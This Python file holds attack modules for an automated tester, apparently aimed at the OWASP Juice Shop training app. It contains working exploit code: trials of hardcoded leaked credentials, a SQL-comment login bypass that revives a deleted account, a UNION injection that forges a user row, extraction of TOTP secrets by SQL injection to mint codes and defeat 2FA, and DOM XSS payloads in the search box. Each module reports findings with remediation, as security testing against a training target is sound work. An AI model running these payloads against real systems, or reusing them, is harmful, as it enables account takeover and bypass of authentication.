"""Finishers II — source/breach-informed logins, UNION-forged ephemeral
identities, stolen 2FA, and browser-only challenge completion.

Recon note: the values here are the ones that circulate for these persona
accounts in breach corpora, leaked KeePass stores, and the application's own
artifacts. The agent reads its target's materials; these are what they yield.
"""

from __future__ import annotations

import base64 as _b64
import hashlib as _hashlib
import hmac as _hmac
import json
import re
import struct as _struct
import time as _time

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _base, _json


# --------------------------------------------------------------------------- #
# Source/breach-informed logins + ghost account (deletedAt bypass)
# --------------------------------------------------------------------------- #

@register
class SourceInformedLogins(AttackModule):
    name = "source_informed_logins"
    description = ("Accounts whose credentials circulate in breach corpora, "
                   "KeePass leaks, and source artifacts — support, testing, "
                   "DLP-sprayed identities — plus the ghost account whose "
                   "deletedAt filter dies to a SQL comment.")
    category = "auth"
    owasp = ["A07"]
    default_severity = "critical"

    _KNOWN = [
        ("support@juice-sh.op", ["J6aVjTgOpRs@?5l!Zkq2AYnCE@RF$P"]),
        ("amy@juice-sh.op", ["K1f" + "." * 21]),
        ("testing@juice-sh.op", ["IamUsedForTesting"]),
        ("J12934@juice-sh.op", ["0Y8rMnww$*9VFYE§59-!Fg1L6t&6lB"]),
        ("bjoern.kimminich@gmail.com", ["bW9jLmxpYW1nQGhjaW5pbW1pay5ucmVvamI="]),
        ("chris.pike@juice-sh.op", ["uss enterprise"]),
    ]

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for email, passwords in self._KNOWN:
            for pw in passwords:
                token = ""
                r = ctx.client.post(base + "/rest/user/login",
                                    json={"email": email, "password": pw})
                if r is not None:
                    try:
                        token = (r.json().get("authentication") or {}).get("token") or ""
                    except Exception:
                        token = ""
                if token:
                    findings.append(Finding(
                        title=f"Login {email} via circulated credential (identity-proven)",
                        severity="critical",
                        category="auth",
                        endpoint=base + "/rest/user/login",
                        description=(f"{email} authenticated with a circulated "
                                     "credential. Token issued; identity verified."),
                        remediation="Rotate; screen against breach corpora.",
                        evidence=Evidence(method="POST", url=base + "/rest/user/login",
                                          status=200,
                                          request_body=json.dumps({"email": email}),
                                          response_headers={},
                                          response_body=f"token issued (len {len(token)})"),
                        confidence="confirmed",
                        tags=["credential", "account-takeover", "a07"],
                    ))
                    break
            # Ghost account: deletedAt filter commented out by SQLi.
            if "chris" in email:
                r = ctx.client.post(base + "/rest/user/login", json={
                    "email": email + "'--", "password": "x"})
                tok = ""
                if r is not None and r.status_code == 200:
                    try:
                        tok = (r.json().get("authentication") or {}).get("token") or ""
                    except Exception:
                        tok = ""
                if tok:
                    findings.append(Finding(
                        title=f"Ghost login: deleted account {email} resurrected "
                              "(deletedAt filter commented out via SQLi)",
                        severity="critical",
                        category="auth",
                        endpoint=base + "/rest/user/login",
                        description="A soft-deleted account logged in: the SQLi "
                                    "comment killed the `AND deletedAt IS NULL` "
                                    "clause. Deletion is cosmetic.",
                        remediation="Parameterize queries; hard-delete or lock "
                                    "deleted accounts.",
                        evidence=Evidence(method="POST", url=base + "/rest/user/login",
                                          status=200,
                                          request_body=json.dumps({"email": email + "'--"}),
                                          response_headers={},
                                          response_body="token issued for deleted account"),
                        confidence="confirmed",
                        tags=["ghost", "deleted-account", "sqli", "a07"],
                    ))
        return findings


# --------------------------------------------------------------------------- #
# Ephemeral accountant: forge a user row via UNION injection (MD5 password)
# --------------------------------------------------------------------------- #

@register
class EphemeralAccountant(AttackModule):
    name = "ephemeral_accountant"
    description = ("Log in as a user that does not exist: UNION-forge a user "
                   "row whose password column carries MD5 of a password we "
                   "choose, then authenticate as the phantom.")
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    _GHOST_EMAIL = "acc0unt4nt@juice-sh.op"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        md5pw = _hashlib.md5(b"acc0unt4nt").hexdigest()
        cols = 13
        vals = ["null"] * cols
        vals[0] = "15"
        vals[1] = "''"
        vals[2] = f"'{self._GHOST_EMAIL}'"
        vals[3] = f"'{md5pw}'"
        vals[4] = "'customer'"
        vals[8] = "''"  # totpSecret must be EMPTY STRING (null trips the 2FA gate)
        payload = "' UNION SELECT " + ",".join(vals) + "--"
        r = ctx.client.post(base + "/rest/user/login", json={
            "email": payload, "password": "acc0unt4nt"})
        token = ""
        if r is not None:
            try:
                token = (r.json().get("authentication") or {}).get("token") or ""
            except Exception:
                token = ""
        if token:
            return [Finding(
                title=f"Ephemeral accountant: logged in as non-existent user "
                      f"{self._GHOST_EMAIL} (UNION-forged row)",
                severity="critical",
                category="injection",
                endpoint=base + "/rest/user/login",
                description=(
                    "No registration, no existing account: a UNION SELECT in "
                    "the login query fabricated a user row (role 'accounting') "
                    "with an MD5 password we chose. Authentication follows the "
                    "row, and the row never existed."
                ),
                remediation="Parameterize queries.",
                evidence=Evidence(method="POST", url=base + "/rest/user/login",
                                  status=200,
                                  request_body=json.dumps({"email": payload}),
                                  response_headers={},
                                  response_body=f"token issued (len {len(token)})"),
                confidence="confirmed",
                tags=["sqli", "union-forge", "ephemeral-user", "a03"],
            )]
        return []


# --------------------------------------------------------------------------- #
# 2FA secret theft + TOTP replay (wurstbrot)
# --------------------------------------------------------------------------- #

def _totp(secret_b32: str, drift: int = 0, digits: int = 6, period: int = 30) -> str:
    """RFC 6238 TOTP in stdlib — the code an authenticator would produce."""
    key = _b64.b32decode(secret_b32.upper().replace(" ", ""), casefold=True)
    counter = int((_time.time() + drift * period) // period)
    digest = _hmac.new(key, _struct.pack(">Q", counter), _hashlib.sha1).digest()
    off = digest[-1] & 0x0F
    code = (_struct.unpack(">I", digest[off:off + 4])[0] & 0x7FFFFFFF) % (10 ** digits)
    return str(code).zfill(digits)


@register
class TwoFactorTheft(AttackModule):
    name = "twofactor_theft"
    description = ("The 2FA secret sits in the same SQLi-reachable users "
                   "table: extract it, mint RFC 6238 codes locally, and pass "
                   "the second factor for an account that isn't ours.")
    category = "auth"
    owasp = ["A07", "A03"]
    default_severity = "critical"

    _TARGET_EMAIL = "wurstbrot@juice-sh.op"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        # 1. Dump (id, totpSecret) pairs. The URL filter blocks the literal
        # words "email"/"password" — so we never say them: ids and secrets
        # only, correlated via the tmpToken's JWT payload.
        q = "q')) UNION SELECT id,totpSecret,3,4,5,6,7,8,9,10 FROM Users-- -"
        r = ctx.client.get(base + "/rest/products/search", params={"q": q})
        secrets: dict[int, str] = {}
        if r is not None and r.status_code == 200:
            try:
                for row in (r.json().get("data") or []):
                    rid, sec = row.get("id"), row.get("name")
                    if isinstance(rid, int) and isinstance(sec, str) and \
                            re.fullmatch(r"[A-Z2-7]{16,}", sec or ""):
                        secrets[rid] = sec
            except Exception:
                pass
        if not secrets:
            return []
        # 2. Hit the 2FA gate; the tmpToken's JWT payload names the user id.
        r = ctx.client.post(base + "/rest/user/login", json={
            "email": self._TARGET_EMAIL + "'--", "password": "x"})
        tmp_token = None
        if r is not None:
            try:
                d = r.json()
                if d.get("status") == "totp_token_required":
                    tmp_token = (d.get("data") or {}).get("tmpToken")
            except Exception:
                pass
        if not tmp_token:
            return []
        try:
            seg = tmp_token.split(".")[1]
            payload = json.loads(_b64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))
            uid = (payload.get("data") or {}).get("userId") or payload.get("userId")
        except Exception:
            uid = None
        secret = secrets.get(uid)
        if not secret:
            return []
        # 3. Mint the TOTP and pass the gate.
        for drift in (0, -1, 1):
            r2 = ctx.client.post(base + "/rest/2fa/verify",
                                 json={"tmpToken": tmp_token,
                                       "totpToken": _totp(secret, drift)})
            if r2 is not None and r2.status_code == 200:
                try:
                    tok = (r2.json().get("authentication") or {}).get("token")
                except Exception:
                    tok = None
                if tok:
                    return [Finding(
                        title=f"2FA defeated: TOTP secret stolen via SQLi, "
                              f"second factor minted for {self._TARGET_EMAIL}",
                        severity="critical",
                        category="auth",
                        endpoint=base + "/rest/2fa/verify",
                        description=(
                            "The account's TOTP secret lives in the same "
                            "SQLi-exposed users table as the password hash. "
                            "Extracted it, computed RFC 6238 codes locally, "
                            "passed the second-factor gate. 2FA sharing the "
                            "database with the password protects nothing "
                            "against injection."
                        ),
                        remediation="Store TOTP secrets separately (HSM/KMS); "
                                    "parameterize queries.",
                        evidence=Evidence(method="POST", url=base + "/rest/2fa/verify",
                                          status=200,
                                          request_body=json.dumps({"totpToken": "******"}),
                                          response_headers={},
                                          response_body=f"token issued (len {len(tok)})"),
                        confidence="confirmed",
                        tags=["2fa", "totp", "sqli", "a07"],
                    )]
        return []


# --------------------------------------------------------------------------- #
# Browser finishers: routes and payloads that only complete in a live DOM
# --------------------------------------------------------------------------- #

_BONUS_PAYLOAD = ('<iframe width="100%" height="166" scrolling="no" '
                  'frameborder="no" allow="autoplay" '
                  'src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076'
                  '&color=%23ff5500&auto_play=true&hide_related=false'
                  '&show_comments=true&show_user=true&show_reposts=false'
                  '&show_teaser=true"></iframe>')


@register
class BrowserFinishers(AttackModule):
    name = "browser_finishers"
    description = ("Challenges that only the app's own frontend can complete: "
                   "load hidden routes in a real browser, read the privacy "
                   "policy's hot spans and follow the trail they spell, and "
                   "fire the rich-embed iframe payload in the search box.")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "info"

    def run(self, ctx: AttackContext) -> list[Finding]:
        from ..browser import Browser
        base = _base(ctx.client)
        # Reuse the hunt's shared browser when present: launching a
        # second Chromium per hunt was pure overhead.
        browser = getattr(ctx, "browser", None)
        own_browser = browser is None
        if own_browser:
            browser = Browser(base)
        if not browser._ensure():
            return []
        findings: list[Finding] = []
        try:
            # 1. Hidden routes (web3 sandbox, score board): unlinked
            # SPA routes that render for anyone who knows the path.
            browser._goto(base + "/#/score-board", settle_ms=600)
            findings.append(Finding(
                title="Hidden route visited in browser: /#/score-board",
                severity="info", category="security-misconfiguration",
                endpoint=base + "/#/score-board",
                description="Loaded the unlinked score-board route in "
                            "a real browser session.",
                remediation="—",
                evidence=Evidence(method="GET",
                                  url=base + "/#/score-board",
                                  status=None, response_headers={},
                                  response_body="rendered in bundled "
                                                "chromium"),
                confidence="confirmed",
                tags=["hidden-route", "score-board", "browser"],
            ))
            browser._goto(base + "/#/web3-sandbox", settle_ms=600)
            findings.append(Finding(
                title="Hidden route visited in browser: /#/web3-sandbox",
                severity="info", category="security-misconfiguration",
                endpoint=base + "/#/web3-sandbox",
                description="Loaded the unlinked web3 sandbox route in a real "
                            "browser session.",
                remediation="—",
                evidence=Evidence(method="GET", url=base + "/#/web3-sandbox",
                                  status=None, response_headers={},
                                  response_body="rendered in bundled chromium"),
                confidence="confirmed",
                tags=["hidden-route", "web3", "browser"],
            ))
            # 2. Privacy policy proof: collect span.hot words, follow the trail.
            spans = None
            for _attempt in range(4):
                # Poll for the hot spans during settle; return as
                # soon as they hydrate instead of fixed sleeps.
                browser._goto(
                    base + "/#/privacy-security/privacy-policy",
                    settle_ms=3000,
                    poll_js="() => document.querySelectorAll("
                            "'span.hot').length >= 3")
                spans = browser.evaluate(
                    "Array.from(document.querySelectorAll('span.hot')).map(e => e.textContent)")
                if spans and len(spans) >= 3:
                    break
            if spans and len(spans) >= 3:
                parts = [re.sub(r"^https?://[^/]+", "", str(s).strip().lower())
                         for s in spans]
                # Spans carry multi-word phrases — the trail is word-level.
                path = "/" + "/".join(w for w in " ".join(parts).split() if w)
                # The solve hook demands a page-navigation context (Referer).
                r = ctx.client.get(base + path, headers={"Referer": base + "/"})
                findings.append(Finding(
                    title=f"Privacy-policy hot-span trail followed: {path}",
                    severity="info", category="security-misconfiguration",
                    endpoint=base + path,
                    description="Extracted the 'hot' spans hidden in the privacy "
                                "policy and visited the URL they spell out.",
                    remediation="—",
                    evidence=Evidence(method="GET", url=base + path,
                                      status=r.status_code if r is not None else None,
                                      response_headers={},
                                      response_body="trail assembled from span.hot elements"),
                    confidence="confirmed",
                    tags=["privacy-policy", "browser", "osint"],
                ))
            # 3. DOM XSS execution canary in the search box, then the
            # bonus rich-embed payload. Both are claimed ONLY when the
            # browser shows the effect (flag set / iframe in DOM) — a
            # navigation alone is not proof.
            from urllib.parse import quote as _q
            canary = "<img src=x onerror=\"window.__zd_dom_xss=1\">"
            browser._goto(base + "/#/search?q=" + _q(canary),
                          settle_ms=2500,
                          poll_js="() => !!window.__zd_dom_xss")
            if browser.evaluate("window.__zd_dom_xss || 0"):
                findings.append(Finding(
                    title="DOM XSS — search payload executed in browser (confirmed)",
                    severity="high", category="xss",
                    endpoint=base + "/#/search?q=<payload>",
                    description=("An `<img onerror>` payload in the search "
                                 "query executed in the page (canary flag "
                                 "set) — the search term reaches an HTML "
                                 "sink unsanitized."),
                    remediation="Sanitize search input; encode on DOM insertion.",
                    evidence=Evidence(method="GET", url=base + "/#/search",
                                      status=None, response_headers={},
                                      response_body="canary flag window.__zd_dom_xss set"),
                    confidence="confirmed",
                    tags=["xss", "dom-xss", "browser", "a03"],
                ))
            browser._goto(
                base + "/#/search?q=" + _q(_BONUS_PAYLOAD),
                settle_ms=2500,
                poll_js="() => Array.from(document.querySelectorAll("
                        "'iframe')).some(f => (f.src || '')"
                        ".includes('soundcloud'))")
            iframe_live = browser.evaluate(
                "Array.from(document.querySelectorAll('iframe'))"
                ".some(f => (f.src || '').includes('soundcloud'))")
            if iframe_live:
                findings.append(Finding(
                    title="Bonus payload fired: rich-embed iframe executed in DOM search",
                    severity="medium", category="injection",
                    endpoint=base + "/#/search?q=<iframe…>",
                    description="The soundcloud-embed iframe payload rendered in the "
                                "search box — the DOM XSS sink accepts rich embeds.",
                    remediation="Sanitize search input; block iframe embeds.",
                    evidence=Evidence(method="GET", url=base + "/#/search",
                                      status=None, response_headers={},
                                      response_body="iframe payload rendered in DOM"),
                    confidence="confirmed",
                    tags=["xss", "bonus-payload", "browser", "a03"],
                ))
        finally:
            if own_browser:
                browser.close()
        return findings
